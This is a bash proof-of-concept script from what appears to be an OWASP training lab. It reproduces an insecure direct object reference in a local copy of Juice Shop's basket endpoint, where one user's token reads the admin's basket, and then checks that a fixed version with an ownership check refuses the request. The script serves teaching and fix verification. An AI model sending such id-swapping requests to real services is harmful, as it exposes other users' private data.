#!/usr/bin/env bash
# ARES OWASP Lab 012 — Juice Shop "View Basket" IDOR — reproducible PoC
# Observable side effect: Jim (own basket id 2) requests /rest/basket/1 and reads
# the ADMIN's basket contents. Fixed endpoint returns 401 for a mismatched id.
# Mirrors the real Juice Shop challenge. Scope: 127.0.0.1 only. Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4012}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null "$BASE/rest/basket/2" -H 'Authorization: Bearer tok_jim' && return 0; sleep 0.1; done; return 1; }
start() { PORT="$PORT" node "$1/app.js" >/tmp/ares012_"$1".log 2>&1 & SRV_PID=$!; wait_up || { cat /tmp/ares012_"$1".log; exit 1; }; }
stop() { kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3; }

echo "== [VULNERABLE] src/app.js (real Juice Shop retrieveBasket) =="
start src
echo "-- Jim reads his OWN basket (id=2): expected:"
curl -s "$BASE/rest/basket/2" -H 'Authorization: Bearer tok_jim'; echo
echo "-- Jim reads the ADMIN's basket (id=1): THE ATTACK:"
ATTACK=$(curl -s "$BASE/rest/basket/1" -H 'Authorization: Bearer tok_jim')
echo "   $ATTACK"
if echo "$ATTACK" | grep -q 'secret admin promo'; then
  echo ">>> IDOR CONFIRMED: Jim read the admin's basket (cross-user object access)."
else
  echo ">>> not reproduced"; exit 1
fi
stop

echo
echo "== [FIXED] fixed/app.js (ownership check on user.bid) =="
start fixed
echo "-- Jim's own basket (id=2) still works:"
curl -s -w ' [HTTP %{http_code}]' "$BASE/rest/basket/2" -H 'Authorization: Bearer tok_jim' -o /dev/null; echo
echo "-- Jim attempts the admin's basket (id=1):"
DEF=$(curl -s -w ' [HTTP %{http_code}]' "$BASE/rest/basket/1" -H 'Authorization: Bearer tok_jim')
echo "   $DEF"
if echo "$DEF" | grep -q 'does not belong to you'; then
  echo ">>> FIX VERIFIED: cross-user basket access denied (401)."
else
  echo ">>> FIX FAILED"; exit 1
fi
